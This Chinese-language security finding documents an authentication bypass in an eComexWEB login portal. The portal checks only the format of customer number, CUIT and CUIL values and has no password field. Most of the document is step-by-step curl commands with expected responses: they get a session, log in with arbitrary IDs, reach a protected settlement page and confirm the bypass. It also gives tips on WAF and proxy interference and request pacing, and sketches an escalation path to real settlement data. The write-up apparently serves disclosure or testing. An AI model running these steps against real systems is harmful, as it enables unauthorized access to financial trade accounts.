# eComexWEB 登录仅格式校验 → 匿名签发已认证会话（auth-bypass）

## 0. 定位与指纹
- 入口：`https://<HOST>/eComexWEB/login.action`
- 技术栈：遗留 Struts2（`*.action`），西语界面，`<title>Login</title>`
- 登录表单字段只有三个「标识」：`usuario`（Nro Cliente）、`cuit`、`cuil`，提交钮 `name=action:validarAcceso`
- **没有任何 password / PIN / OTP / 密钥字段** ← 这是本条的核心指纹
- action 名可独立寻址：匿名 GET `/eComexWEB/validarAcceso.action` → 200 / 1159B `<title>eComex - Consultas</title>`（同一签发逻辑）；`POST action:logout` → 404（无此 action）

## 1. 前置条件
1. 公网可达 `https://<HOST>/eComexWEB/`（本例位于 F5 ASM 之后，但登录/业务路径本身放行，无需绕 WAF）
2. 无需任何账号、口令、令牌、Cookie
3. 任意纯数字 usuario + 任意 11 位 CUIT/CUIL（**不需要**校验位正确，也不需要客户真实存在）

## 2. 复现步骤（只读）

### 步骤 1：取匿名 JSESSIONID
```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" \
  -c ck.txt -D h1.txt \
  'https://<HOST>/eComexWEB/login.action'
```
期望：`HTTP/1.1 200 OK`，约 1703B，`<title>Login</title>`，`Set-Cookie: JSESSIONID=...`
表单里只有 `usuario/cuit/cuil` 与 `name=action:validarAcceso` 按钮。

### 步骤 2：用「格式合法」的任意身份登录
```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" \
  -b ck.txt -c ck.txt -D h2.txt \
  --data 'usuario=999999999&cuit=20111111112&cuil=20111111112&action:validarAcceso=Generar+Sesion' \
  'https://<HOST>/eComexWEB/login.action'
```
期望：`200 OK`、约 1157B、`<title>eComex - Consultas</title>`（登录成功页）。
该 JSESSIONID 自此处于**已认证**状态。

### 步骤 3：带会话访问业务 action（鉴权闸被越过）
```bash
curl -sk --noproxy '*' -b ck.txt -A "$ARTEX_UA" \
  -w '\n[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/solicitudLiquidacionOperacion.action'
```
期望：`200`、约 1908B、`<title>Solicitud de Liquidacion</title>`，
正文 `Debe ingresar una Operación válida antes de poder liquidarla` 及 liquidar 表单 JS。

### 步骤 4：无会话负控（证明步骤 3 的放行来自会话）
```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" \
  -w '\n[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/solicitudLiquidacionOperacion.action'
```
期望：`200`、**33B**、`<h1>Acceso No Autorizado</h1>`。

## 3. 判据
| 观察 | 结论 |
|---|---|
| 登录表单只有 usuario/cuit/cuil、无口令字段 | 认证设计缺陷，口令面为空 |
| 任意数字 usuario + 任意 11 位 cuit/cuil → `eComex - Consultas` | 格式校验即签发已认证会话 |
| 同一会话打业务 action → `Solicitud de Liquidacion` | 会话通过业务鉴权闸 |
| 无会话打同一 URL → 33B `Acceso No Autorizado` | 放行确因会话，排除业务页本身匿名可读 |
| cuit=33517471450（校验位错）仍登录成功 | 无 CUIT 校验位校验 |
| usuario=zz26034q1 → `El campo usuario debe contener solo caracteres numéricos` | 唯一校验是字符/长度格式 |

## 4. 负控与常见失败原因
- `Ingrese Cuit`（空值）→ 只校验非空
- `El campo usuario debe contener solo caracteres numéricos`（含字母）→ 只校验纯数字
- 任意 11 位 CUIT/CUIL（含校验位错误）均被接受 → 无存在性校验
- 若步骤 1 不是 Login 表单而是 403 / 固定长度 HTML 拦截页：被前置边缘（F5 BIG-IP ASM）拦，不是应用不存在，先处理边缘
- 若步骤 3 也返回 `Acceso No Autorizado`：① Cookie 没带上（`-b` 路径/域名不匹配）；② 步骤 2 实际未成功（看 title 是否为 `eComex - Consultas`）；③ 登录后 JSESSIONID 被轮换而仍用旧值
- 代理污染：必须 `curl --noproxy '*'`（Python `trust_env=False`），否则代理页会造出假 200/假正文
- 限速：实测间隔 3.2s 稳定；单次测试 15 个只读请求即可完成全部判定

## 5. 当前利用边界（不要夸大）
- `solicitudLiquidacionOperacion.action` 仅凭会话返回的是**页面壳**（提示"需先输入有效 Operación"），并未渲染客户数据。
- 尝试带 `token` + `operacion` 兑换真实清算数据时返回 **500**，原因为本地 token 过期 / 与会话绑定 —— 本次未取得客户数据、也未提交任何交易。
- 潜在升级链（未验证到数据层）：该系统与同站点匿名签发 url-transactional token 的 BFF 组合，可能形成「格式登录会话 + 匿名 token → 查看/发起真实清算请求」；本轮仅确认到业务页可达这一层。
- 所有验证均为零写只读（未提交 liquidar 表单）。

## 6. 相关条目
- 同目标 OBE 侧 COMEX 预付款 BFF 完全未授权（`/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0`）是**另一套应用**的不同缺陷，可并列作为同一业务域的攻击面。